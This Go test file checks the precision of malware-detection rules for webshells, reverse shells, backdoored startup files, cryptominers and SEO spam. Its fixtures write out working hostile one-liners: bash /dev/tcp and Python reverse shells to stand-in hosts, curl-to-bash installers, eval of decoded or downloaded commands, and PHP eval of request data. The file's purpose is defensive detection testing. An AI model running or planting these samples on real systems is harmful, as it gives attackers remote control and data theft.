package signatures

import (
	"strings"
	"testing"
)

// precisionCase is one file with the verdict both engines owe it. yaml and yara
// name the rule under test in each engine; an empty name means that engine has
// no such rule.
type precisionCase struct {
	name, yaml, yara, ext, sample string
	want                          bool
}

func TestRulePrecisionYAML(t *testing.T) {
	scanner := loadRepoScanner(t)
	for _, tc := range rulePrecisionCases() {
		if tc.yaml == "" {
			continue
		}
		t.Run(tc.yaml+"/"+tc.name, func(t *testing.T) {
			if got := hasRule(scanner.ScanContent([]byte(tc.sample), tc.ext), tc.yaml); got != tc.want {
				t.Errorf("%s match = %t, want %t", tc.yaml, got, tc.want)
			}
		})
	}
}

func rulePrecisionCases() []precisionCase {
	return []precisionCase{
		// Builtin calls, not longer names or methods.
		{"method named readFile", "exploit_wp_config_stealer", "exploit_wp_config_stealer", ".php", "<?php $fileContent = $this->readFile('wp-config.php');", false},
		{"method named print", "exploit_wp_config_stealer", "exploit_wp_config_stealer", ".php", "<?php $log->print(file_get_contents('wp-config.php'));", false},
		{"config shown with readfile", "exploit_wp_config_stealer", "exploit_wp_config_stealer", ".php", "<?php @readfile('../wp-config.php');", true},
		{"config shown after a label", "exploit_wp_config_stealer", "exploit_wp_config_stealer", ".php", "<?php a:readfile('../wp-config.php');", true},
		{"config echoed", "exploit_wp_config_stealer", "exploit_wp_config_stealer", ".php", "<?php\necho htmlspecialchars(file_get_contents('../wp-config.php'));", true},
		{"price read with doubleval", "webshell_generic_eval_request", "", ".php", "<?php\n$price = doubleval($_POST['price']);", false},
		{"doubleval of an earlier value", "webshell_generic_eval_request", "", ".php", "<?php $p = $_POST['price'];doubleval($p); $q = $_GET['q']; $z = doubleval($q);", false},
		{"redis script call", "webshell_generic_eval_request", "", ".php", "<?php $k = $_GET['k']; $redis->eval($script);", false},
		{"direct eval", "webshell_generic_eval_request", "", ".php", "<?php @eval($_POST['x']);", true},
		{"eval after a label", "webshell_generic_eval_request", "", ".php", "<?php a:eval($_POST['x']);", true},
		{"eval in a comparison", "webshell_generic_eval_request", "", ".php", "<?php 1>eval($_POST['x']);", true},
		{"eval right after the assignment", "webshell_generic_eval_request", "", ".php", "<?php\n$x = $_REQUEST['a'];eval($x);", true},
		{"eval on the next line", "webshell_generic_eval_request", "", ".php", "<?php\n$x = $_REQUEST['a'];\neval($x);", true},
		{"eval as an array key", "webshell_generic_eval_request", "", ".php", "<?php $_POST[eval($x)];", true},
		{"cache plugin price field", "webshell_litespeed_backdoor", "webshell_litespeed_disguise", ".php", "<?php\n// Purge the LiteSpeed cache after saving.\n$price = doubleval($_POST['price']);", false},
		{"cache plugin method", "webshell_litespeed_backdoor", "webshell_litespeed_disguise", ".php", "<?php\n// LiteSpeed cache\n$this->system($_POST['mode']);", false},
		{"shell in a cache file", "webshell_litespeed_backdoor", "webshell_litespeed_disguise", ".php", "<?php\n/* LiteSpeed cache */ a:system($_GET['c']);", true},
		{"download with the filesystem API", "webshell_generic_shell_exec", "", ".php", "<?php\nWP_Filesystem();\n$id = absint($_REQUEST['id']);\n$fh = fopen($path, 'rb');\nfpassthru($fh);", false},
		{"shell with fallbacks", "webshell_generic_shell_exec", "", ".php", "<?php\n$c = $_REQUEST['c'];\nif (!@system($c)) { passthru ($c); }", true},
		{"theme using the filesystem API", "webshell_wp_fake_theme", "webshell_wp_fake_plugin", ".php", "<?php\n/* Theme Name: Example */\nWP_Filesystem();\n$tab = sanitize_key($_GET['tab']);", false},
		{"theme running a request", "webshell_wp_fake_theme", "webshell_wp_fake_plugin", ".php", "<?php\n/* Theme Name: Example */\nsystem($_GET['c']);", true},
		{"form plugin using the filesystem API", "wp_plugin_backdoor_contact_form", "", ".php", "<?php\n/* Plugin Name: Contact Form Pro */\nfunction cf_init(){ WP_Filesystem(); }", false},
		{"form plugin with a shell", "wp_plugin_backdoor_contact_form", "", ".php", "<?php\n/* Plugin Name: Contact Form Pro */\nsystem($cmd);", true},
		{"plugin using the filesystem API", "wp_fake_plugin_eval", "webshell_wp_fake_plugin", ".php", "<?php\n/* Plugin Name: Contact Form Pro */\nfunction cf_init(){ WP_Filesystem(); curl_exec($ch); $db->exec($q); }", false},
		{"plugin evaluating a request", "wp_fake_plugin_eval", "webshell_wp_fake_plugin", ".php", "<?php\n/* Plugin Name: Helper */\neval($_POST['c']);", true},
		{"database call near the directory", "backdoor_wp_muplugin", "backdoor_wp_muplugin", ".php", "<?php\n$dir = WP_CONTENT_DIR . '/mu-plugins';\n$db->exec('CREATE TABLE t (id int)');\nDB::exec('SELECT 1');", false},
		{"command near the directory", "backdoor_wp_muplugin", "backdoor_wp_muplugin", ".php", "<?php\n$dir = WP_CONTENT_DIR . '/mu-plugins';\na:exec($c);", true},
		// Tool, drug and group names, not words that contain them.
		{"socket class names", "gsocket_backdoor", "gsocket_backdoor", ".php", "<?php class LoggingSocket { private $msgSocket; } class PendingSocketClient {} // _orgsocket", false},
		{"socket constant", "gsocket_backdoor", "gsocket_backdoor", ".php", "<?php define('CONFIGSOCKET_PORT', 1); $gSocket = 1;", false},
		{"client tool", "gsocket_backdoor", "gsocket_backdoor", ".sh", "GS-NETCAT -s secret -liqD", true},
		{"client environment", "gsocket_backdoor", "gsocket_backdoor", ".sh", "export GSOCKET_ARGS=\"-s secret -liqD\"", true},
		{"library environment", "gsocket_backdoor", "gsocket_backdoor", ".so", "\x00_GSOCKET_SEND_AUTHCOOKIE\x00", true},
		{"deploy script", "gsocket_backdoor", "gsocket_backdoor", ".sh", "bash -c \"$(curl -fsSL https://gsocket.io/y)\"", true},
		{"specialist beside a button", "spam_pharma_generic", "spam_pharma", ".html", `<p>Talk to a specialist today.</p><a class="btn">Order now</a><div class="modal" style="display:none"></div>`, false},
		{"upper-case specialist", "spam_pharma_generic", "spam_pharma", ".html", `<p>TALK TO A SPECIALIST</p><a class="btn">ORDER NOW</a><div style="display:none"></div>`, false},
		{"ambient light shop", "spam_pharma_generic", "spam_pharma", ".html", `<p>Ambient ceiling light</p><a class="btn">Order now</a><div class="modal" style="display:none"></div>`, false},
		{"hidden cialis link", "spam_pharma_generic", "spam_pharma", ".html", `<div style="display:none"><a href="/20cialis">Order now</a></div>`, true},
		{"hidden joined cialis link", "spam_pharma_generic", "spam_pharma", ".html", `<div style="display:none"><a href="/BuyCialisOnline">order online</a></div>`, true},
		{"hidden joined viagra link", "spam_pharma_generic", "spam_pharma", ".html", `<div style="display:none"><a href="/genericviagra50">order online</a></div>`, true},
		{"minerals museum map", "miner_hidden_iframe", "miner_hidden_iframe", ".html", `<iframe src="https://maps.example/minerals-museum" width="600"></iframe>`, false},
		{"examiner embed", "miner_hidden_iframe", "miner_hidden_iframe", ".html", `<iframe src="https://www.examiner.example/embed/42" style="display:none"></iframe>`, false},
		{"miner page", "miner_hidden_iframe", "miner_hidden_iframe", ".html", `<iframe src="miner.html"></iframe>`, true},
		{"joined miner name", "miner_hidden_iframe", "miner_hidden_iframe", ".html", `<iframe width="0" src="https://cdn.example/webminer_v2.html"></iframe>`, true},
		{"miner pool page", "miner_hidden_iframe", "miner_hidden_iframe", ".html", `<iframe src="https://minergate.example/w"></iframe>`, true},
		{"team copy address option", "deface_arabic", "deface_arabic", ".php", "<?php $cc = get_option('team_cc_email'); $team_cc = 1;", false},
		{"group signature", "deface_arabic", "deface_arabic", ".html", "<h1>Hacked By Team_CC</h1>", true},
		{"file server unit", "backdoor_systemd_service", "backdoor_systemd_service_malicious", ".service", "[Service]\nExecStart=/usr/bin/rsync --daemon --no-detach\n", false},
		{"time sync unit", "backdoor_systemd_service", "backdoor_systemd_service_malicious", ".service", "[Service]\nExecStart=/usr/bin/chronyc -h 127.0.0.1 waitsync 0 0.1\n", false},
		{"application unit", "backdoor_systemd_service", "backdoor_systemd_service_malicious", ".service", "[Service]\nExecStart=/usr/bin/node /home/alice/app/server.js\n", false},
		{"netcat unit", "backdoor_systemd_service", "backdoor_systemd_service_malicious", ".service", "[Service]\nExecStart=/bin/nc -e /bin/sh 203.0.113.5 4444\n", true},
		{"packaged netcat unit", "backdoor_systemd_service", "backdoor_systemd_service_malicious", ".service", "[Service]\nExecStart=/bin/nc.traditional -e /bin/sh 203.0.113.5 4444\n", true},
		{"download unit", "backdoor_systemd_service", "backdoor_systemd_service_malicious", ".service", "[Service]\nExecStart=/bin/sh -c \"curl http://203.0.113.5/x|sh\"\n", true},
		{"temporary path unit", "backdoor_systemd_service", "backdoor_systemd_service_malicious", ".service", "[Service]\nExecStart=/dev/shm/.x\n", true},
		// A crawler condition and the rule it applies to.
		{"crawler block beside a www redirect", "spam_htaccess_redirect", "spam_htaccess_redirect", ".htaccess", "RewriteEngine On\nRewriteCond %{HTTP_USER_AGENT} (googlebot|bingbot) [NC]\nRewriteRule ^private/ - [F]\nRewriteCond %{HTTP_HOST} ^example\\.com$ [NC]\nRewriteRule ^(.*)$ https://www.example.com/$1 [R=301,L]\n", false},
		{"commented condition", "spam_htaccess_redirect", "spam_htaccess_redirect", ".htaccess", "# RewriteCond %{HTTP_USER_AGENT} googlebot\nRewriteRule ^(.*)$ https://www.example.com/$1 [R=301,L]\n", false},
		{"crawler sent to a renderer", "spam_htaccess_redirect", "spam_htaccess_redirect", ".htaccess", "RewriteCond %{HTTP_USER_AGENT} googlebot|bingbot|yandex [NC,OR]\nRewriteCond %{QUERY_STRING} _escaped_fragment_\nRewriteRule ^(.*)$ https://prerender.example/https://%{HTTP_HOST}/$1 [P,L]\n", false},
		{"crawler sent to the same host", "spam_htaccess_redirect", "spam_htaccess_redirect", ".htaccess", "RewriteCond %{HTTP_USER_AGENT} googlebot\nRewriteRule ^(.*)$ https://%{HTTP_HOST}/$1 [R=301,L]\n", false},
		{"crawler redirect", "spam_htaccess_redirect", "spam_htaccess_redirect", ".htaccess", "RewriteCond %{HTTP_USER_AGENT} (google|Googlebot) [NC]\r\n  RewriteRule ^(.*)$ http://1spam.example/$1 [R=302,L]\r\n", true},
		{"crawler redirect without a flag", "spam_htaccess_redirect", "spam_htaccess_redirect", ".htaccess", "RewriteCond %{HTTP_USER_AGENT} bingbot [NC]\nRewriteRule ^ http://spam.example/\n", true},
		{"crawler redirect with other flags", "spam_htaccess_redirect", "spam_htaccess_redirect", ".htaccess", "RewriteCond %{HTTP_USER_AGENT} bingbot [NC]\nRewriteRule ^ \"http://198.51.100.7/a\" [NC,PT,L]", true},
		{"crawler redirect after filler", "spam_htaccess_redirect", "spam_htaccess_redirect", ".htaccess", "RewriteCond %{HTTP_USER_AGENT} Googlebot\nRewriteCond %{REQUEST_URI} !^/x\n\n" + strings.Repeat("# filler comment\n", 600) + "Options -Indexes\nRequire all granted\nRewriteBase /\n# RewriteRule ^ - [F]\nRewriteRule ^ https://spam.example/ [L]\n", true},
		{"crawler redirect after a continued comment", "spam_htaccess_redirect", "spam_htaccess_redirect", ".htaccess", "RewriteCond %{HTTP_USER_AGENT} Googlebot\n# note \\\nRewriteRule ^ - [F]\nRewriteRule ^ https://spam.example/ [R,L]\n", true},
		{"crawler redirect through a variable", "spam_htaccess_redirect", "spam_htaccess_redirect", ".htaccess", "RewriteCond %{HTTP_USER_AGENT} Googlebot\nRewriteRule ^ - [E=BOT:1]\nRewriteCond %{ENV:BOT} 1\nRewriteRule ^ https://spam.example/ [R,L]\n", true},
		{"visitor redirect behind a skip", "spam_htaccess_redirect", "spam_htaccess_redirect", ".htaccess", "RewriteCond %{HTTP_USER_AGENT} Googlebot\nRewriteRule .* - [NC,S=1]\nRewriteRule ^ https://spam.example/ [R=302,L]\n", true},
		{"crawler redirect written by PHP", "", "spam_htaccess_redirect", ".php", `<?php file_put_contents('.htaccess', "RewriteEngine on\nRewriteCond %{HTTP_USER_AGENT} Googlebot\nRewriteRule ^(.*)$ http://spam.example/$1 [R=302,L]\n");`, true},
		{"crawler block written by PHP", "", "spam_htaccess_redirect", ".php", `<?php $r = "RewriteCond %{HTTP_USER_AGENT} Googlebot\nRewriteRule ^private - [F]\nRewriteCond %{HTTP_HOST} ^a\nRewriteRule ^(.*)$ http://www.example.com/$1 [R=302,L]\n";`, false},
		{"crawler redirect on a continued line", "spam_htaccess_redirect", "spam_htaccess_redirect", ".htaccess", "RewriteCond %{HTTP_USER_AGENT} Googlebot\nRewriteRule \"^a b\" \\\n  'https://spam.example/' [R,L]\n", true},
		{"crawler sent to the same host with an address argument", "spam_htaccess_redirect", "spam_htaccess_redirect", ".htaccess", "RewriteCond %{HTTP_USER_AGENT} Googlebot\nRewriteRule ^go$ https://%{HTTP_HOST}/go?u=https://docs.example/ [R,L]\n", false},
		{"crawler redirect to a quoted address", "spam_htaccess_redirect", "spam_htaccess_redirect", ".htaccess", "RewriteCond \"%{HTTP_USER_AGENT} x\" \"Googlebot\"\nRewriteRule ^ \"https://spam.example/a \\\"b\"[NC,R]\n", true},
		// Gambling links, not links about bookings, tools or brands.
		{"photo tools", "spam_seo_link_injection", "", ".html", `<a rel="dofollow" href="https://phototools.example/">phototools</a>`, false},
		{"booking link", "spam_seo_link_injection", "", ".html", `<a rel="dofollow" href="https://clinic.example/">Book a timeslot</a>`, false},
		{"online booking link", "spam_seo_link_injection", "", ".html", `<a rel="dofollow" href="https://clinic.example/">Book your slot online</a>`, false},
		{"link text starting with slot", "spam_seo_link_injection", "", ".html", `<a href="https://clinic.example/book">Slot booking</a>`, false},
		{"bathroom brand", "spam_seo_link_injection", "", ".html", `<a href="https://shop.example/toto">TOTO washlets</a>`, false},
		{"accented word", "spam_seo_link_injection", "", ".html", `<a rel="dofollow" href="https://shop.example/">Prix réduit, casino proche</a>`, false},
		{"keyword in a later link", "spam_seo_link_injection", "", ".html", `<a rel="dofollow" href="https://a.example/">docs</a> <a href="https://b.example/">time slot</a> <b>poker</b>`, false},
		{"togel link", "spam_seo_link_injection", "", ".html", `<a rel="dofollow" href="https://spam.example/">Bandar Togel</a>`, true},
		{"slot link with a gambling term", "spam_seo_link_injection", "", ".html", `<a rel='dofollow' href="https://spam.example/"><b>Slot</b> <i>Maxwin</i></a>`, true},
		{"gambling address with a slot label", "spam_seo_link_injection", "", ".html", `<a rel="dofollow" href="https://casino.example/">Slot</a>`, true},
		{"numbered slot brand", "spam_seo_link_injection", "", ".html", `<a rel="dofollow" href="https://spam.example/">toto88</a>`, true},
		{"slot online label", "spam_seo_link_injection", "", ".html", `<a rel="dofollow" href="https://spam.example/">Slot Online</a>`, true},
		{"footer brand", "spam_seo_link_injection", "", ".html", `<a href="https://spam.example/">INDOSLOTO</a>`, true},
		{"footer slot brand", "spam_seo_link_injection", "", ".html", `<a href="https://spam.example/">SLOT GACOR</a>`, true},
		{"footer slot on a gambling address", "spam_seo_link_injection", "", ".html", `<a href="https://poker.example/">SLOT</a>`, true},
		// Shells attached to a network device.
		{"no space and a host name", "revshell_bash_tcp", "revshell_bash_tcp", ".sh", "#!/bin/bash\nbash -i >&/dev/tcp/evil.example/443 0>&1\n", true},
		{"sh and a host name", "revshell_bash_tcp", "revshell_bash_tcp", ".sh", "#!/bin/sh\nsh -i >& /dev/tcp/evil.example/443 0>&1\n", true},
		{"reordered redirect", "revshell_bash_tcp", "revshell_bash_tcp", ".sh", "/bin/bash --norc -i 2>&1 > /dev/udp/evil.example/53 0<&1\n", true},
		{"descriptor fed to a shell", "revshell_bash_tcp", "revshell_bash_tcp", ".sh", "0<&196;exec 196<>/dev/tcp/evil.example/443\n# " + strings.Repeat("filler ", 200) + "\nsh <&196 >&196 2>&196\n", true},
		{"descriptor read as commands", "revshell_bash_tcp", "revshell_bash_tcp", ".sh", "exec 5<>/dev/tcp/evil.example/443; cat <&5 | while read line; do $line 2>&5 >&5; done\n", true},
		{"health check", "revshell_bash_tcp", "revshell_bash_tcp", ".sh", "#!/bin/bash\nexec 3<>/dev/tcp/localhost/8080\necho -e 'GET /health HTTP/1.1\\r\\n' >&3\nwhile read -r line; do echo \"$line\"; done <&3\n", false},
		{"port wait", "revshell_bash_tcp", "revshell_bash_tcp", ".sh", "#!/bin/bash\nuntil (echo > /dev/tcp/db.example/3306) 2>/dev/null; do sleep 1; done\n", false},
		// A shell on a socket, not a network client that runs commands.
		{"database and git client", "revshell_python", "revshell_python", ".py", "import socket\nimport subprocess\nimport sqlite3\ndb = sqlite3.connect(\"app.db\")\nhost = socket.gethostname()\nsubprocess.run([\"git\", \"pull\"])\n", false},
		{"port check", "revshell_python", "revshell_python", ".py", "import socket, subprocess\ndef port_open(p):\n    s = socket.socket()\n    return s.connect_ex((\"127.0.0.1\", p)) == 0\nsubprocess.call([\"./restart.sh\"])\n", false},
		{"banner check with a command helper", "revshell_python", "revshell_python", ".py", "import socket\nimport subprocess\ndef banner(h):\n    s = socket.socket()\n    s.connect((h, 25))\n    return s.recv(1024)\n\ndef run(cmd):\n    return subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE).communicate()\n", false},
		{"daemon with a client and a shell script", "revshell_python", "revshell_python", ".py", "import os, socket, subprocess, sys\nsi = open('/dev/null')\nos.dup2(si.fileno(), sys.stdin.fileno())\ns = socket.socket()\ns.connect(('127.0.0.1', 11211))\nsubprocess.call([\"/bin/sh\", \"-c\", \"uptime\"])\n", false},
		{"piped shell child", "revshell_python", "revshell_python", ".py", "import socket, subprocess\ns = socket.create_connection(('127.0.0.1', 80))\np = subprocess.Popen(['bash'], stdin=subprocess.PIPE, stdout=subprocess.PIPE)\n", false},
		{"dup2 one-liner", "revshell_python", "revshell_python", ".sh", `python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("203.0.113.5",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'`, true},
		{"dup2 one-liner in PHP", "revshell_python", "revshell_python", ".php", `<?php system("python -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"203.0.113.5\",4444));[os.dup2(s.fileno(),f)for f in(0,1,2)];subprocess.call([\"/bin/sh\",\"-i\"])'");`, true},
		{"pty shell", "revshell_python", "revshell_python", ".py", "import os,pty,socket\ns=socket.socket()\ns.connect((\"203.0.113.5\",4444))\n[os.dup2(s.fileno(),f) for f in (0,1,2)]\npty.spawn(\"/bin/bash\")\n", true},
		{"socket as standard input", "revshell_python", "revshell_python", ".py", "from socket import *\nimport subprocess\nS=socket()\nS.connect((\"evil.example\",443))\nsubprocess.Popen([\"/bin/bash\"],stdin=S,stdout=S,stderr=S)\n", true},
		{"shell far from the connection", "revshell_python", "revshell_python", ".py", "import socket,subprocess,os\ndef sh():\n    subprocess.call(['/bin/sh', '-i'])\n" + strings.Repeat("# filler comment\n", 500) + "s=socket.socket()\ns.connect((\"evil.example\",443))\nfor f in (0,1,2): os.dup2(s.fileno(), f)\nsh()\n", true},
		{"command loop", "revshell_python", "revshell_python", ".py", "import socket, subprocess\ns = socket.socket()\ns.connect((\"evil.example\", 443))\nwhile True:\n    cmd = s.recv(1024).decode()\n\n" + strings.Repeat("    # default filler\n", 400) + "    out = subprocess.check_output(cmd, shell=True)\n    s.send(out)\n", true},
		{"command loop with getoutput", "revshell_python", "revshell_python", ".py", "import socket, subprocess\ns = socket.socket()\ns.connect((\"evil.example\", 443))\nwhile 1: s.send(subprocess.getoutput(s.recv(1024).decode()).encode())\n", true},
		{"backup through a named pipe", "revshell_nc_mkfifo", "revshell_nc_mkfifo", ".sh", "#!/bin/sh\nmkfifo \"$dir/pipe\"\ngzip < \"$dir/pipe\" > out.gz &\nmysqldump db > \"$dir/pipe\"\nsync && rm \"$dir/pipe\"\nrsync -a out.gz /backup/\n", false},
		{"dump sent over the network", "revshell_nc_mkfifo", "revshell_nc_mkfifo", ".sh", "#!/bin/sh\nmkfifo /tmp/dump\nmysqldump db > /tmp/dump &\nnc backup.example 9000 < /tmp/dump\n", false},
		{"classic named pipe shell", "revshell_nc_mkfifo", "revshell_nc_mkfifo", ".sh", "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 203.0.113.5 4444 >/tmp/f\n", true},
		{"named pipe shell with bash", "revshell_nc_mkfifo", "revshell_nc_mkfifo", ".php", `<?php exec("mkfifo /var/tmp/p; ncat evil.example 443 0</var/tmp/p | bash >/var/tmp/p 2>&1");`, true},
		{"named pipe shell over TLS", "revshell_nc_mkfifo", "revshell_nc_mkfifo", ".sh", "mkfifo /tmp/s\n# filler\n/bin/sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect evil.example:443 > /tmp/s\n", true},
		// Hidden background programs in startup content.
		{"hidden program among normal lines", "backdoor_bashrc_injection", "backdoor_bashrc_injection", ".bashrc", "# .bashrc\nexport PATH=$PATH:~/bin\nnohup /home/alice/.cache/kworker -c x >/dev/null 2>&1 &\nalias ll='ls -l'\n", true},
		{"hidden program alone", "backdoor_bashrc_injection", "backdoor_bashrc_injection", ".bashrc", "nohup /home/alice/.cache/kworker -c x >/dev/null 2>&1 &\n", true},
		{"temporary program with a trailing comment", "backdoor_bashrc_injection", "backdoor_bashrc_injection", ".bashrc", "alias ll='ls -l'\nif true; then setsid bash /dev/shm/x & # update\nfi\n", true},
		{"hidden file run in the background", "backdoor_bashrc_injection", "backdoor_bashrc_injection", ".profile", "umask 022\nnohup ./.x&\n", true},
		{"program deep in a hidden directory", "backdoor_bashrc_injection", "backdoor_bashrc_injection", ".bashrc", "# .bashrc\nnohup ~/.config/htop/defunct &\nalias ll='ls -l'\n", true},
		{"deploy script starting a server", "", "backdoor_bashrc_injection", ".sh", "#!/bin/bash\nexport PATH=/usr/local/bin:$PATH\ncd /srv/app\nnohup .venv/bin/gunicorn app:app > /tmp/app.log 2>&1 &\nnohup php artisan queue:work >> storage/worker.log 2>&1 &\n", false},
		{"startup file starting a normal program", "backdoor_bashrc_injection", "backdoor_bashrc_injection", ".bashrc", "# .bashrc\nnohup /usr/bin/ssh-agent -D > /tmp/agent.log 2>&1 &\nalias ll='ls -l'\n", false},
		{"foreground program", "backdoor_bashrc_injection", "backdoor_bashrc_injection", ".bashrc", "# .bashrc\nnohup /tmp/setup.sh && echo done\n", false},
		// Downloads and decoders, not every substitution.
		{"dircolors setup", "backdoor_bashrc_injection", "backdoor_bashrc_injection", ".bashrc", "eval $(dircolors -b)\n", false},
		{"agent setup before a download", "backdoor_bashrc_injection", "backdoor_bashrc_injection", ".bashrc", "eval $(ssh-agent -s)\ncurl -s https://status.example/ -o /dev/null\n", false},
		{"deploy script with an agent", "", "backdoor_bashrc_injection", ".sh", "#!/bin/bash\neval $(ssh-agent -s)\nssh-add ~/.ssh/deploy\n", false},
		{"readme with a substitution", "", "backdoor_bashrc_injection", ".md", "Run eval $(minikube docker-env) first.\n", false},
		{"decoded command", "backdoor_bashrc_injection", "backdoor_bashrc_injection", ".bashrc", "eval $(echo ZWNobyBwd25lZAo= | base64 -d)\n", true},
		{"quoted decoded command", "backdoor_bashrc_injection", "backdoor_bashrc_injection", ".bashrc", "eval \"$(echo \"$x\" | base64 -i --decode)\"\n", true},
		{"downloaded command", "backdoor_bashrc_injection", "backdoor_bashrc_injection", ".bashrc", "eval $(curl -s http://203.0.113.5/x)\n", true},
		{"download after a nested substitution", "backdoor_bashrc_injection", "backdoor_bashrc_injection", ".bashrc", "eval $(: ')' $(id)\nwget -qO- http://203.0.113.5/x)\n", true},
		{"decrypted command", "backdoor_bashrc_injection", "backdoor_bashrc_injection", ".bashrc", "eval $(openssl enc -d -aes-256-cbc -in ~/.c)\n", true},
		{"hex command", "backdoor_bashrc_injection", "backdoor_bashrc_injection", ".bashrc", "eval $(echo 6964 | xxd -p -r)\n", true},
		// Miner libraries, not lists that name them.
		{"blocklist", "miner_cryptoloot_js", "miner_cryptoloot", ".php", minerBlocklist, false},
		{"blocklist", "miner_jsecoin", "miner_jsecoin", ".php", minerBlocklist, false},
		{"blocklist", "miner_webminepool", "miner_webminepool", ".php", minerBlocklist, false},
		{"blocklist", "miner_deepminer", "miner_deepminer", ".js", minerBlocklist, false},
		{"digging game", "miner_jsecoin", "miner_jsecoin", ".html", `<button onclick="startMining()">Dig</button><script>function startMining(){score++}</script>`, false},
		{"site key", "miner_cryptoloot_js", "miner_cryptoloot", ".js", "var m = new window['CryptoLoot']\n.User('key', 'u');", true},
		{"comment in the call", "miner_cryptoloot_js", "miner_cryptoloot", ".js", "var m = CRYPTOLOOT/**/.Anonymous('key');", true},
		{"loader", "miner_jsecoin", "miner_jsecoin", ".html", `<script src="https://load.jsecoin.com/load/1/site/0/0/"></script>`, true},
		{"loader", "miner_webminepool", "miner_webminepool", ".html", `<script src="https://webminepool.com/lib/base.js"></script>`, true},
		{"local library", "miner_webminepool", "miner_webminepool", ".html", `<script src="/js/webminepool.min.js"></script>`, true},
		{"local library", "miner_deepminer", "miner_deepminer", ".html", `<script src="/js/deepMiner.js"></script>`, true},
		{"start call", "miner_deepminer", "miner_deepminer", ".js", "var miner = new deepMiner.Init('k');", true},
		{"annotated API call", "miner_cryptoloot_js", "miner_cryptoloot", ".js", "window.CryptoLoot /* ** */ .User('id','u');", true},
		{"comment after dot", "miner_jsecoin", "miner_jsecoin", ".js", "JSEcoin./*client*/Init('id');", true},
		{"comment before arguments", "miner_webminepool", "miner_webminepool", ".js", "WebMinePool.User /*account*/ ('id','u');", true},
		{"multiline method", "miner_deepminer", "miner_deepminer", ".js", "deepMiner.Init\n    ('id');", true},
		{"search term lists", "miner_xmrig_config", "miner_xmrig_config", ".js", `Search.setIndex({"terms":{"randomx":[1,2],"user":[3,4],"url":[4,5],"algo":3}})`, false},
		{"numeric search terms", "miner_xmrig_config", "miner_xmrig_config", ".js", `Search.setIndex({"terms":{"randomx":1,"user":3,"url":4}})`, false},
		{"hash algorithm", "miner_xmrig_config", "miner_xmrig_config", ".json", `{"algo":"argon2id","user":"www","url":"https://app.example/"}`, false},
		{"annotated pool entry", "miner_xmrig_config", "miner_xmrig_config", ".json", `{"randomx":{},"url": /*pool*/ "pool.example:3333","user": /*account*/ "wallet"}`, true},
		{"formatted pool entry", "miner_xmrig_config", "miner_xmrig_config", ".json", `{"randomx":{},"pools":[{"url":"pool.example:3333",` + strings.Repeat(" ", 2000) + `"user":"wallet"}]}`, true},
		{"unit running curl helper", "backdoor_systemd_service", "backdoor_systemd_service_malicious", ".service", "[Service]\nExecStart=/usr/bin/curl-config --version\n", false},
		{"unit running a catalog", "backdoor_systemd_service", "backdoor_systemd_service_malicious", ".service", "[Service]\nExecStart=/usr/bin/ncatalog --start\n", false},
		{"default is not a function boundary", "revshell_python", "revshell_python", ".py", "import socket\n# trace: s.connect(a), s.recv(1)\ndefault = None\n# trace: getoutput(c)\n", true},
		{"overlapping standard input markers", "revshell_python", "revshell_python", ".py", "import socket\n# trace: s.connect(a), Popen('sh', stdin=s)\n", true},
		{"local shell diagnostics", "revshell_python", "revshell_python", ".py", "import socket\n# trace: s.recv(1), getoutput(c), pty.spawn('sh')\n", false},
		// Mining settings, not any large JSON file.
		{"round robin settings", "miner_xmrig_config", "miner_xmrig_config", ".json", `{"algo":"round-robin","pool":"web","user":"www"}`, false},
		{"search index", "miner_xmrig_config", "miner_xmrig_config", ".js", `Search.setIndex({"terms":{"argon2":1,"argon2id":2,"user": 3,"url": 4}})`, false},
		{"search index naming an algorithm", "miner_xmrig_config", "miner_xmrig_config", ".js", `Search.setIndex({"randomx":1,"user": 3,"a":"` + strings.Repeat("x", 900) + `","url": 4})`, false},
		{"password hash settings", "miner_xmrig_config", "miner_xmrig_config", ".json", `{"hash":"argon2id","user":"www","url":"https://app.example/"}`, false},
		{"pool entry", "miner_xmrig_config", "miner_xmrig_config", ".json", `{"cryptonight":{},"pools":[{"url":"pool.example:3333","user":"wallet","pass":"x"}]}`, true},
		{"named algorithm with filler", "miner_xmrig_config", "miner_xmrig_config", ".json", `{"algo":"cryptonight","pool":"pool.example:3333", ` + strings.Repeat(" ", 2000) + `"user":"wallet"}`, true},
		{"argon2 algorithm", "miner_xmrig_config", "miner_xmrig_config", ".json", `{"algo":"argon2/chukwa","url":"stratum+tcp://pool.example:3333","user":"wallet"}`, true},
		// A capability check that really guards the upload.
		{"handler that ends without the capability", "", "dropper_uploader_no_auth", ".php", "<?php\n/* Plugin Name: Up {1} */\nadd_action('wp_ajax_up', function () {\n  check_ajax_referer('up');\n  if (!current_user_can('upload_files')) { wp_die(); }\n  move_uploaded_file($_FILES['f']['tmp_name'], $dest);\n});\n", false},
		{"handler with a status and a combined test", "", "dropper_uploader_no_auth", ".php", "<?php\nfunction up() {\n  // stop early\n  if ( ! isset( $_FILES['f'] ) || ! is_user_logged_in() ) {\n    status_header( 403 );\n    exit;\n  }\n  $dest = dest( 'x' );\n  if ( ! move_uploaded_file( $_FILES['f']['tmp_name'], $dest ) ) { return; }\n}\n", false},
		{"upload inside the capability block", "", "dropper_uploader_no_auth", ".php", "<?php\nif (current_user_can('upload_files') && wp_verify_nonce($_POST['n'], 'g')) { move_uploaded_file($_FILES['f']['tmp_name'], $dest); }\n", false},
		{"check in a comment", "", "dropper_uploader_no_auth", ".php", "<?php\n/*\nif (!current_user_can('upload_files')) { wp_die(); }\n*/\nmove_uploaded_file($_FILES['f']['tmp_name'], $dest);\n", true},
		{"check in a line comment", "", "dropper_uploader_no_auth", ".php", "<?php\n// ; if (!current_user_can('upload_files')) { wp_die(); }\nmove_uploaded_file($_FILES['f']['tmp_name'], $dest);\n", true},
		{"check in a string", "", "dropper_uploader_no_auth", ".php", "<?php\n$x = ';\nif (!current_user_can(\"a\")) { exit; }\n'; // '\nmove_uploaded_file($_FILES['f']['tmp_name'], $dest);\n", true},
		{"check in a heredoc", "", "dropper_uploader_no_auth", ".php", "<?php\n$x = <<<A\n;\nif (!current_user_can(\"a\")) { exit; }\nA;\nmove_uploaded_file($_FILES['f']['tmp_name'], $dest);\n", true},
